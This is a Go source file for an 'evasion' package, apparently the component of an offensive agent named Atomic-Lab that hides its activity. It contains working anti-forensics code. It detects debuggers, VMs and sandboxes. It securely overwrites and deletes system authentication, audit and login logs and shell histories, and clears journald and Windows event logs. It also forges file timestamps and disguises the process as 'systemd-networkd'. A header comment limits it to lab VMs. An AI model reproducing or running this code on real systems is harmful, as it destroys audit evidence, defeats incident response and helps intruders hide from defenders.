// Package evasion implements concealment and anti-forensics helpers used by
// the Atomic-Lab agent: anti-debug / anti-VM / sandbox detection, log wiping,
// timestamp spoofing and process-name masquerading. Lab VMs only.
package evasion

import (
	"context"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"time"
)

// Check is one detection probe result.
type Check struct {
	Category string `json:"category"` // debugger | vm | sandbox | environment
	Name     string `json:"name"`
	Detected bool   `json:"detected"`
	Detail   string `json:"detail,omitempty"`
}

// Report summarizes all probes.
type Report struct {
	Platform   string  `json:"platform"`
	Debugger   bool    `json:"debugger_detected"`
	VM         bool    `json:"vm_detected"`
	Sandbox    bool    `json:"sandbox_detected"`
	Suspicious bool    `json:"suspicious"`
	Checks     []Check `json:"checks"`
}

// Inspect runs all platform probes without modifying the host.
func Inspect() Report {
	checks := platformChecks()
	r := Report{Platform: runtime.GOOS + "/" + runtime.GOARCH, Checks: checks}
	for _, c := range checks {
		if !c.Detected {
			continue
		}
		switch c.Category {
		case "debugger":
			r.Debugger = true
		case "vm":
			r.VM = true
		case "sandbox":
			r.Sandbox = true
		}
	}
	r.Suspicious = r.Debugger || r.VM || r.Sandbox
	return r
}

// CleanOptions controls anti-forensics log/history removal.
type CleanOptions struct {
	// Root prefixes default absolute system paths (tests use a temp dir).
	Root string
	// LogPaths and HistoryPaths are removed (and securely overwritten when
	// Secure is set).
	LogPaths     []string
	HistoryPaths []string
	Extra        []string
	// Secure overwrites file contents with zeros before unlinking.
	Secure bool
	// Journal asks journalctl to rotate and vacuum logs (Linux only).
	Journal bool
	// EventLogs clears Windows event logs via wevtutil (Windows only).
	EventLogs bool
}

// DefaultCleanOptions returns the standard Linux log/history targets for a
// home directory. On Windows it returns the default event-log policy.
func DefaultCleanOptions(home string) CleanOptions {
	o := CleanOptions{Secure: true, Journal: runtime.GOOS == "linux", EventLogs: runtime.GOOS == "windows"}
	if runtime.GOOS == "windows" {
		return o
	}
	o.LogPaths = []string{
		"/var/log/auth.log", "/var/log/secure", "/var/log/syslog", "/var/log/messages",
		"/var/log/kern.log", "/var/log/cron", "/var/log/daemon.log", "/var/log/audit/audit.log",
		"/var/log/btmp", "/var/log/wtmp", "/var/log/lastlog", "/var/log/faillog", "/var/run/utmp",
	}
	if home != "" {
		for _, f := range []string{".bash_history", ".zsh_history", ".python_history", ".mysql_history", ".psql_history", ".rediscli_history", ".viminfo", ".lesshst", ".wget-hsts", ".local/share/fish/fish_history"} {
			o.HistoryPaths = append(o.HistoryPaths, filepath.Join(home, f))
		}
	}
	if home != "/root" {
		o.HistoryPaths = append(o.HistoryPaths, "/root/.bash_history", "/root/.zsh_history")
	}
	return o
}

// CleanReport describes what CleanLogs did.
type CleanReport struct {
	Wiped          []string          `json:"wiped"`
	Bytes          int64             `json:"bytes_overwritten_or_removed"`
	Secure         bool              `json:"secure"`
	Errors         map[string]string `json:"errors,omitempty"`
	PlatformAction []string          `json:"platform_actions,omitempty"`
}

func (o CleanOptions) resolve(p string) string {
	if o.Root == "" {
		return p
	}
	// Already rooted (explicit test path or default path under Root)?
	if strings.HasPrefix(p, o.Root+string(filepath.Separator)) {
		return p
	}
	return filepath.Join(o.Root, p)
}

// CleanLogs removes the configured logs and shell histories and invokes the
// platform log-store cleanup (journalctl / wevtutil) when requested.
func CleanLogs(ctx context.Context, o CleanOptions) CleanReport {
	rep := CleanReport{Secure: o.Secure}
	seen := map[string]bool{}
	all := make([]string, 0, len(o.LogPaths)+len(o.HistoryPaths)+len(o.Extra))
	all = append(all, o.LogPaths...)
	all = append(all, o.HistoryPaths...)
	all = append(all, o.Extra...)
	for _, raw := range all {
		if strings.TrimSpace(raw) == "" {
			continue
		}
		p := o.resolve(raw)
		if seen[p] {
			continue
		}
		seen[p] = true
		fi, err := os.Lstat(p)
		if err != nil {
			if os.IsNotExist(err) {
				continue
			}
			if rep.Errors == nil {
				rep.Errors = map[string]string{}
			}
			rep.Errors[p] = err.Error()
			continue
		}
		if fi.IsDir() {
			if rep.Errors == nil {
				rep.Errors = map[string]string{}
			}
			rep.Errors[p] = "refusing to wipe directory"
			continue
		}
		n, err := wipePath(p, o.Secure)
		if err != nil {
			if rep.Errors == nil {
				rep.Errors = map[string]string{}
			}
			rep.Errors[p] = err.Error()
			continue
		}
		rep.Wiped = append(rep.Wiped, p)
		rep.Bytes += n
	}
	actions, errs := platformClean(ctx, o)
	rep.PlatformAction = actions
	for k, v := range errs {
		if rep.Errors == nil {
			rep.Errors = map[string]string{}
		}
		rep.Errors[k] = v
	}
	return rep
}

// wipePath overwrites (optional) and removes a regular file or symlink.
func wipePath(path string, secure bool) (int64, error) {
	fi, err := os.Lstat(path)
	if err != nil {
		return 0, err
	}
	if fi.Mode()&os.ModeSymlink != 0 {
		return 0, os.Remove(path)
	}
	size := fi.Size()
	if secure && size > 0 {
		f, err := os.OpenFile(path, os.O_WRONLY, 0)
		if err != nil {
			return 0, err
		}
		buf := make([]byte, 32*1024)
		remaining := size
		for remaining > 0 {
			n := int64(len(buf))
			if remaining < n {
				n = remaining
			}
			if _, err := f.Write(buf[:n]); err != nil {
				f.Close()
				return 0, err
			}
			remaining -= n
		}
		if err := f.Sync(); err != nil {
			f.Close()
			return 0, err
		}
		if err := f.Close(); err != nil {
			return 0, err
		}
	}
	if err := os.Remove(path); err != nil {
		return 0, err
	}
	return size, nil
}

// WipeFile securely overwrites and removes a single file.
func WipeFile(path string) (int64, error) {
	return wipePath(path, true)
}

// Timestomp sets a file's access/modification (and on Windows creation) times.
func Timestomp(path string, t time.Time) error {
	if err := timestompPlatform(path, t); err != nil {
		return err
	}
	return os.Chtimes(path, t, t)
}

// SpoofTimesFrom copies the timestamps of a reference file onto path.
func SpoofTimesFrom(path, ref string) error {
	fi, err := os.Stat(ref)
	if err != nil {
		return err
	}
	return Timestomp(path, fi.ModTime())
}

// Masquerade changes the visible process name (Linux: prctl PR_SET_NAME and
// argv; other platforms: argv) to a benign-looking name.
func Masquerade(name string) error {
	if strings.TrimSpace(name) == "" {
		name = "systemd-networkd"
	}
	return masqueradePlatform(name)
}

// ReadAllLimited reads up to limit bytes from path (helper for log dumps).
func ReadAllLimited(path string, limit int64) ([]byte, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	if limit <= 0 {
		limit = 1 << 20
	}
	return io.ReadAll(io.LimitReader(f, limit))
}

// Describe rendering for logs.
func (r Report) Describe() string {
	var b strings.Builder
	fmt.Fprintf(&b, "platform=%s debugger=%v vm=%v sandbox=%v", r.Platform, r.Debugger, r.VM, r.Sandbox)
	for _, c := range r.Checks {
		if c.Detected {
			fmt.Fprintf(&b, "; %s: %s", c.Name, c.Detail)
		}
	}
	return b.String()
}
